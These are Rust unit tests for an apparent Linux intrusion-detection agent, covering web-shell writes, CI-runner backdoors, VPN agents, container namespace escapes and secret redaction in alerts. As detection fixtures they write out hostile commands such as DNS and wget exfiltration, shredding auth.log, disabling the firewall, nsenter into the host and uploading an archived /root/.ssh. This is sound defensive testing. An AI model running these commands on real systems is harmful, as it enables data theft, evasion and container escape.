        // outside web context: root or a deploy user copying a release, admin via sudo
        assert_eq!(foreign_cache_writer("/usr/bin/rsync", &ch(&["rsync", "bash", "sshd"]), false), None);
        assert_eq!(foreign_cache_writer("/usr/bin/cp", &ch(&["cp", "sudo", "bash", "sshd"]), true), None);
        assert_eq!(foreign_cache_writer("", &ch(&["sh", "php-fpm8.3"]), true), None);
        // stays an alarm: web shell writes with a shell tool, as web account without login, php copied to /tmp
        assert_eq!(foreign_cache_writer("/usr/bin/dash", &ch(&["sh", "php-fpm8.3", "php-fpm8.3"]), true), Some("critical"));
        assert_eq!(foreign_cache_writer("/usr/bin/wget", &ch(&["wget", "sh", "apache2"]), true), Some("critical"));
        assert_eq!(foreign_cache_writer("/usr/bin/cp", &ch(&["cp", "bash", "cron"]), true), Some("high"));
        assert_eq!(foreign_cache_writer("/tmp/php", &ch(&["php", "sh", "php-fpm8.3"]), true), Some("critical"));
        assert_eq!(foreign_cache_writer("/usr/bin/python3.12", &ch(&["python3", "bash"]), true), Some("high"));
    }

    #[test]
    fn docker_cli_plugins() {
        assert!(docker_cli_plugin("/root/.docker/cli-plugins/docker-compose", Some("/usr/bin/docker")));
        assert!(docker_cli_plugin("/home/deploy/.docker/cli-plugins/docker-buildx", Some("/usr/bin/docker")));
        // stays an alarm: other parent (by path), no parent, other hidden folder, web account home, sub folder, odd name
        for (exe, parent) in [
            ("/root/.docker/cli-plugins/docker-compose", Some("/tmp/docker")),
            ("/root/.docker/cli-plugins/docker-compose", Some("/usr/bin/bash")),
            ("/root/.docker/cli-plugins/docker-compose", None),
            ("/root/.docker/cli-plugins/docker-compose", Some("/usr/bin/docker (deleted)")),
            ("/root/.x/docker-compose", Some("/usr/bin/docker")),
            ("/var/www/.docker/cli-plugins/docker-compose", Some("/usr/bin/docker")),
            ("/root/.docker/cli-plugins/sub/docker-x", Some("/usr/bin/docker")),
            ("/root/.docker/cli-plugins/kworker", Some("/usr/bin/docker")),
            ("/home/a/../../tmp/.docker/cli-plugins/docker-x", Some("/usr/bin/docker")),
        ] {
            assert!(!docker_cli_plugin(exe, parent), "{exe} {parent:?}");
        }
        // the folder itself still counts as hidden for everything else
        assert!(odd_exe("/root/.docker/cli-plugins/docker-compose", None).is_some());
    }
}

/// Plan B6: CI agents (T2-A), overlay agents (T3) and the masking of secrets in detection texts
#[cfg(test)]
mod b6_tests {
    use super::*;

    fn info(comm: &str, exe: &str, cmdline: &str) -> proc::Info {
        proc::Info { pid: 999_998, ppid: 1, comm: comm.into(), exe: exe.into(), cmdline: cmdline.into(), gone: true }
    }
    fn rb(comm: &str, exe: &str, cmd: &str, chain: &[&str]) -> Option<Detection> {
        build_runner(&info(comm, exe, cmd), &chain.iter().map(|s| s.to_string()).collect::<Vec<_>>())
    }

    #[test]
    fn github_branch_is_word_for_word() {
        let r = rb("Runner.Listener", "/home/gh/actions-runner/bin/Runner.Listener", "/home/gh/actions-runner/bin/Runner.Listener run", &[]).unwrap();
        assert_eq!((r.rule.as_str(), r.severity.as_str()), ("build_runner", "high"));
        assert_eq!(r.title, "Self-hosted build runner running: Runner.Listener");
        assert_eq!(r.key, "runner|/home/gh/actions-runner/bin/Runner.Listener");
        assert!(r.detail.contains("npm worms (Shai-Hulud) install one as a backdoor. If your team runs it on purpose, mark it as known."));
        // GitHub runner from /tmp: still high (the raise to critical is for the other kinds only)
        let r = rb("Runner.Listener", "/tmp/actions-runner/bin/Runner.Listener", "Runner.Listener run", &[]).unwrap();
        assert_eq!(r.severity, "high");
        let w = rb("Runner.Listener", "/tmp/.x/actions-runner/bin/Runner.Listener", "Runner.Listener run --name SHA1HULUD", &[]).unwrap();
        assert_eq!((w.severity.as_str(), w.title.as_str()), ("critical", "Self-hosted build runner running: SHA1HULUD (npm worm)"));
    }

    #[test]
    fn other_agents_medium_and_raised() {
        let g = rb("gitlab-runner", "/usr/bin/gitlab-runner", "gitlab-runner run --working-directory /home/gitlab-runner --config /etc/gitlab-runner/config.toml", &["gitlab-runner", "systemd"]).unwrap();
        assert_eq!((g.rule.as_str(), g.severity.as_str()), ("build_runner", "medium"));
        assert_eq!(g.title, "Self-hosted build runner running: GitLab Runner");
        assert_eq!(g.key, "runner|gitlab|/usr/bin/gitlab-runner");
        assert!(g.detail.contains("mark it as known"));
        // program in /tmp → critical; web server in the chain → critical; Azure stays high
        assert_eq!(rb("gitlab-runner", "/tmp/gitlab-runner", "gitlab-runner run", &[]).unwrap().severity, "critical");
        assert_eq!(rb("gitlab-runner", "/usr/bin/gitlab-runner", "gitlab-runner run", &["gitlab-runner", "php-fpm8.3"]).unwrap().severity, "critical");
        assert_eq!(rb("gitlab-runner", "/usr/bin/gitlab-runner", "gitlab-runner run --name sha1hulud-x", &[]).unwrap().severity, "critical");
        assert_eq!(rb("Agent.Listener", "/home/ci/agent/bin/Agent.Listener", "Agent.Listener run", &[]).unwrap().severity, "high");
        // reached through the normal evaluation order (before the tunnel list)
        let d = tunnel_or_disguise(1, &info("buildkite-agent", "/usr/bin/buildkite-agent", "buildkite-agent start"), &[]).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("build_runner", "medium"));
    }

    #[test]
    fn helper_calls_are_no_runner() {
        for (comm, exe, cmd) in [
            ("gitlab-runner", "/usr/bin/gitlab-runner", "gitlab-runner register --registration-token abc"),
            ("gitlab-runner", "/usr/bin/gitlab-runner", "gitlab-runner status"),
            ("buildkite-agent", "/usr/bin/buildkite-agent", "buildkite-agent annotate x"),
            ("java", "/usr/bin/java", "java -jar /usr/share/java/jenkins.war"),
            ("drone", "/usr/local/bin/drone", "drone build ls"),
            ("bash", "/usr/bin/bash", "bash -c echo gitlab-runner"),
            ("vim", "/usr/bin/vim", "vim /etc/gitlab-runner/config.toml"),
        ] {
            assert!(rb(comm, exe, cmd, &[]).is_none(), "{cmd}");
        }
    }

    #[test]
    fn detection_texts_never_carry_secrets() {
        let d = rb("java", "/usr/bin/java", "java -jar /home/jenkins/remoting.jar -url https://ci.example/ -secret 0123abcd4567ef89 -workDir /home/jenkins", &[]).unwrap();
        assert_eq!(d.title, "Self-hosted build runner running: Jenkins agent");
        assert!(!d.detail.contains("0123abcd4567ef89") && d.detail.contains("***REDACTED***"), "{}", d.detail);
        let d = rb("buildkite-agent", "/usr/bin/buildkite-agent", "buildkite-agent start --token xyz123SECRET", &[]).unwrap();
        assert!(!d.detail.contains("xyz123SECRET") && d.detail.contains("--token"), "{}", d.detail);
        let d = rb("Runner.Listener", "/home/gh/actions-runner/bin/Runner.Listener", "Runner.Listener configure --token AABBCCDD1122334455", &[]).unwrap();
        assert!(!d.detail.contains("AABBCCDD1122334455"), "{}", d.detail);
        // every rule goes through det(): a reverse-shell style detail with a password option
        let d = det("x", "high", "t --password hunter2".into(), "mysql --password=hunter2 -h x".into(), &info("sh", "/bin/sh", ""), vec![], "k".into());
        assert!(!d.title.contains("hunter2") && !d.detail.contains("hunter2"));
    }
}

/// Plan B6 / T3: overlay agents through the normal evaluation order
#[cfg(test)]
mod b6_overlay_tests {
    use super::*;

    fn info(comm: &str, exe: &str, cmdline: &str) -> proc::Info {
        proc::Info { pid: 999_997, ppid: 1, comm: comm.into(), exe: exe.into(), cmdline: cmdline.into(), gone: true }
    }
    fn ov(comm: &str, exe: &str, cmd: &str, chain: &[&str]) -> Option<Detection> {
        tunnel_or_disguise(1, &info(comm, exe, cmd), &chain.iter().map(|s| s.to_string()).collect::<Vec<_>>())
    }

    #[test]
    fn overlay_is_information_and_raised_by_context() {
        let d = ov("tailscaled", "/usr/sbin/tailscaled", "/usr/sbin/tailscaled --state=/var/lib/tailscale/tailscaled.state --socket=/run/tailscale/tailscaled.sock --port=41641", &["tailscaled", "systemd"]).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("overlay_agent", "info"));
        assert_eq!(d.title, "Overlay VPN agent started: Tailscale");
        assert_eq!(d.key, "overlay|tailscale|/usr/sbin/tailscaled");
        assert_eq!(ov("zerotier-one", "/usr/sbin/zerotier-one", "zerotier-one -d", &[]).unwrap().severity, "info");
        // outside the package folders: low; temporary/hidden folder: high; web server in the chain: critical
        assert_eq!(ov("tailscaled", "/usr/local/bin/tailscaled", "tailscaled", &[]).unwrap().severity, "low");
        assert_eq!(ov("tailscaled", "/tmp/.x/tailscaled", "tailscaled", &[]).unwrap().severity, "high");
        assert_eq!(ov("tailscaled", "/usr/sbin/tailscaled", "tailscaled", &["tailscaled", "php-fpm8.3"]).unwrap().severity, "critical");
        // the package manager starts the daemon in its post-install script: only noted, still information
        let d = ov("tailscaled", "/usr/sbin/tailscaled", "tailscaled", &["tailscaled", "postinst", "dpkg", "apt"]).unwrap();
        assert_eq!(d.severity, "info");
        assert!(d.detail.contains("package manager"));
    }

    #[test]
    fn overlay_texts_hide_auth_keys() {
        let d = ov("tailscaled", "/usr/sbin/tailscaled", "tailscaled --auth-key=tskey-auth-kABC123CNTRL-abcdefghijk --state=/x", &[]).unwrap();
        assert!(!d.detail.contains("kABC123CNTRL") && !d.title.contains("kABC123CNTRL"), "{}", d.detail);
        assert!(d.detail.contains("--state=/x"));
    }

    #[test]
    fn existing_tunnel_rules_are_unchanged_and_cli_is_silent() {
        // the old tunnel list keeps its rule and severity
        let d = ov("ngrok", "/tmp/ngrok", "ngrok tcp 22", &["ngrok", "php-fpm8.3"]).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("tunnel_tool", "critical"));
        let d = ov("cloudflared", "/usr/bin/cloudflared", "cloudflared tunnel run", &[]).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("tunnel_tool", "high"));
        assert!(ov("cloudflared", "/usr/bin/cloudflared", "cloudflared proxy-dns", &[]).is_none());
        for (c, e, cmd) in [("tailscale", "/usr/bin/tailscale", "tailscale status"), ("zerotier-cli", "/usr/sbin/zerotier-cli", "zerotier-cli listnetworks"), ("vim", "/usr/bin/vim", "vim tailscaled.conf")] {
            assert!(ov(c, e, cmd, &[]).is_none(), "{cmd}");
        }
    }
}

/// Lab harness (Plan B6): evaluates real processes of a lab container (attrappe programs) with the real `on_exec`.
/// Not part of the normal run: `B6_LAB_PIDS=12,13 detect-test --ignored lab_on_exec --nocapture`.
#[cfg(test)]
mod b6_lab {
    #[test]
    #[ignore]
    fn lab_on_exec() {
        for pid in std::env::var("B6_LAB_PIDS").unwrap_or_default().split(',').filter_map(|p| p.trim().parse::<u32>().ok()) {
            match super::on_exec(pid) {
                Some(d) => println!("LAB pid={pid} rule={} sev={} title={:?} key={:?}\nLABDETAIL {}", d.rule, d.severity, d.title, d.key, d.detail.replace('\n', " | ")),
                None => println!("LAB pid={pid} none"),
            }
        }
    }
}

/// m1_ns: mount/nsenter/unshare/chroot/pivot_root – only in web context, and `nsenter -t 1` anywhere (see `namespace.rs`)
#[cfg(test)]
mod m1_ns_tests {
    use super::*;

    fn run(cmd: &str, chain: &[&str], account: Option<&str>, maint: bool) -> Option<Detection> {
        let comm = base(cmd.split_whitespace().next().unwrap_or("")).to_string();
        let p = proc::Info { pid: 999_997, ppid: 1, comm, exe: String::new(), cmdline: cmd.into(), gone: true };
        let chain: Vec<String> = chain.iter().map(|s| s.to_string()).collect();
        namespace_detection_for(&p, &chain, || account.map(str::to_string), || maint)
    }

    #[test]
    fn web_context_reports_the_tools() {
        // web server in the chain (privileged container: even a process that runs as root) and web account outside the server
        for (cmd, sev) in [
            ("mount -t tmpfs none /tmp/x", "medium"),
            ("unshare -r", "medium"),
            ("chroot /mnt/new sh", "medium"),
            ("nsenter -t 1 -m -u -i -n -p sh", "high"),
            ("nsenter --target=1 -a", "high"),
            ("mount -t cgroup -o rdma cgroup /tmp/cgrp", "high"),
            ("mount /dev/sda1 /mnt", "high"),
            ("umount /mnt/x", "medium"),
        ] {
            let d = run(cmd, &["x", "sh", "php-fpm", "systemd"], None, false).unwrap_or_else(|| panic!("{cmd}"));
            assert_eq!((d.rule.as_str(), d.severity.as_str()), ("web_user_namespace", sev), "{cmd}");
            let d = run(cmd, &["x", "bash", "sshd"], Some("www-data"), false).unwrap_or_else(|| panic!("{cmd}"));
            assert_eq!((d.rule.as_str(), d.severity.as_str()), ("web_user_namespace", sev), "{cmd} as account");
        }
        // other program, same thing → other key (reported separately); same program again → same key
        let key = |c: &str| run(c, &["x", "sh", "nginx"], None, false).unwrap().key;
        assert_ne!(key("mount -t tmpfs none /tmp/x"), key("unshare -r"));
        assert_eq!(key("mount -t tmpfs none /tmp/x"), key("mount -t tmpfs none /tmp/y"));
        let mut dd = Dedupe::default();
        let t = Instant::now();
        let a = run("mount -t tmpfs none /tmp/x", &["mount", "sh", "nginx"], None, false).unwrap();
        assert!(dd.admit(&a, t) && !dd.admit(&a, t + Duration::from_secs(5)));
    }

    #[test]
    fn everyday_root_work_stays_quiet() {
        for (cmd, chain) in [
            ("mount -a", vec!["mount", "systemd"]),
            ("mount /dev/sdb1 /mnt/usb", vec!["mount", "bash", "sshd"]),
            ("mount -t tmpfs none /tmp/x", vec!["mount", "containerd-shim"]),
            ("mount -t cgroup2 none /sys/fs/cgroup", vec!["mount", "runc", "containerd-shim"]),
            ("umount /mnt/usb", vec!["umount", "udisksd", "systemd"]),
            ("unshare -r", vec!["unshare", "bash", "sshd"]),
            ("chroot /mnt/new /bin/bash", vec!["chroot", "bash", "sshd"]),
            ("nsenter -t 2345 -n ip a", vec!["nsenter", "bash", "sshd"]),
            ("nsenter --mount=/proc/1/ns/mnt -- mount /dev/x /y", vec!["nsenter", "sh", "csi-driver"]),
            // root cron job / build with a script interpreter: not a web server
            ("mount /mnt/backup", vec!["mount", "sh", "php", "cron"]),
            ("unshare -m sh build.sh", vec!["unshare", "node", "bash"]),
        ] {
            assert!(run(cmd, &chain, None, false).is_none(), "{cmd}");
        }
        // listing the mounts as web account / under the server is discovery (the recon rules decide), not a namespace report
        for cmd in ["mount", "/usr/bin/mount -l", "mount -t ext4"] {
            assert!(run(cmd, &["mount", "sh", "php-fpm"], None, false).is_none(), "{cmd}");
            assert!(run(cmd, &["mount", "bash"], Some("www-data"), false).is_none(), "{cmd}");
        }
        // other programs of the web account
        for cmd in ["systemd-mount /dev/sdb1", "udisksctl mount -b /dev/sdb1", "fusermount3 -u /tmp/.mount_x", "ls /mnt", "mountpoint -q /mnt"] {
            assert!(run(cmd, &["x", "sh", "php-fpm"], Some("www-data"), false).is_none(), "{cmd}");
        }
    }

    #[test]
    fn nsenter_into_the_host_from_anywhere() {
        for cmd in ["nsenter -t 1 -m -u -i -n -p sh", "nsenter --target 1 --mount sh", "nsenter --target=1 -a", "sudo nsenter -t1 -a"] {
            let d = run(cmd, &["nsenter", "sh", "containerd-shim", "systemd"], None, false).unwrap_or_else(|| panic!("{cmd}"));
            assert_eq!((d.rule.as_str(), d.severity.as_str()), ("host_namespace_entered", "medium"), "{cmd}");
        }
        // maintenance / runtime context
        assert!(run("nsenter -t 1 -m sh", &["nsenter", "python3", "ansible-playboo"], None, true).is_none());
        // another target, other tools of an unrelated admin session
        for cmd in ["nsenter -t 4711 -n ip a", "nsenter --target=4711 -m ls", "unshare -r", "mount -t tmpfs none /x"] {
            assert!(run(cmd, &["nsenter", "bash", "sshd"], None, false).is_none(), "{cmd}");
        }
        // the report text never carries a secret from the command line
        let d = run("mount -t cifs -o password=hunter2,user=x //h/s /mnt", &["mount", "sh", "php-fpm"], None, false).unwrap();
        assert!(!d.detail.contains("hunter2"), "{}", d.detail);
    }
}

/// 0.9.17 package R: the rules as the process evaluation sees them (Atomic Red Team commands as fixtures, everyday commands as negatives)
#[cfg(test)]
mod extra_detection_tests {
    use super::*;

    fn run(cmdline: &str, trusted: &[&str], web: bool) -> Option<(String, String)> {
        let p = proc::Info { pid: 999_998, ppid: 1, comm: cmdline.split_whitespace().next().unwrap_or("").rsplit('/').next().unwrap_or("").into(), exe: "/usr/bin/x".into(), cmdline: cmdline.into(), gone: true };
        let t: Vec<String> = trusted.iter().map(|s| s.to_string()).collect();
        extra_detection(999_998, &p, &t, web, &|| t.clone()).map(|d| (d.rule, d.severity))
    }

    #[test]
    fn atomic_commands_fire_in_the_trial_rules() {
        let r = |c: &str| run(c, &[], false);
        // T1048 #4, T1048.002 #4, T1070.004 #3
        assert_eq!(r("dig @8.8.8.8 -p 53 dGhpcyBpcyBhIHNlY3JldCBpbmZvCg==.google.com"), Some(("dns_exfil".into(), "high".into())));
        assert_eq!(r("wget --post-file=/tmp/T1048.002-data.txt --timeout=10 --no-check-certificate https://example.com").map(|x| x.0), Some("file_upload".into()));
        assert_eq!(r("shred -u /tmp/victim-shred.txt"), Some(("traces_wiped".into(), "low".into())));
        // T1686 variants the older rule does not know, T1489 by name
        assert_eq!(r("ufw --force disable").map(|x| x.0), Some("protection_off".into()));
        assert_eq!(r("killall -SIGTERM mysqld").map(|x| x.0), Some("service_killed".into()));
        // everyday commands stay silent
        for c in ["dig example.com", "curl -s https://example.com/health", "curl -d @payload.json https://api.example.com", "ufw status", "systemctl restart mysql", "tar czf /var/backups/a.tgz /etc",
            "truncate -s 0 /var/log/nginx/access.log", "killall -HUP rsyslogd", "ls -la"] {
            assert_eq!(r(c), None, "{c}");
        }
        // web context raises the severity
        assert_eq!(run("killall mysqld", &[], true), Some(("service_killed".into(), "critical".into())));
    }

    #[test]
    fn routine_chains_are_exempt() {
        // cron / systemd service / monitoring agent: no login in between
        assert_eq!(run("killall mysqld", &["killall", "cron"], false), None);
        assert_eq!(run("curl -T /tmp/dump.sql.gz https://backup.example.com/up", &["curl", "bash", "cron"], false), None);
        assert_eq!(run("truncate -s 0 /var/log/syslog", &["truncate", "logrotate"], false), None);
        assert_eq!(run("iptables -t nat -F", &["iptables", "bash", "fail2ban-server"], false), None, "firewall managers");
        assert_eq!(run("shred -u /tmp/key.tmp", &["shred", "bash", "cron"], false), None, "low findings of a scheduled job are dropped");
        assert_eq!(run("shred -u /var/log/auth.log", &["shred", "bash", "cron"], false), Some(("traces_wiped".into(), "medium".into())));
        // a login in the chain is not routine
        assert_eq!(run("killall mysqld", &["killall", "bash", "sshd", "systemd"], false).map(|x| x.0), Some("service_killed".into()));
        // web server: never routine
        assert_eq!(run("killall mysqld", &["killall", "cron"], true).map(|x| x.1), Some("critical".into()));
    }

    #[test]
    fn archive_chain_over_two_processes() {
        let _g = extra::TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        extra::forget_staged();
        assert_eq!(run("tar czf /tmp/chain-test.tgz /home/anna", &[], false), None, "packing alone is no alert");
        assert_eq!(run("curl -T /tmp/chain-test.tgz https://x.example.com/up", &[], false).map(|x| x.0), Some("archive_chain".into()));
        extra::forget_staged();
        assert_eq!(run("tar czf /tmp/chain-test2.tgz /root/.ssh", &[], true), Some(("archive_chain".into(), "critical".into())), "packed by the web server");
        extra::forget_staged();
    }
}
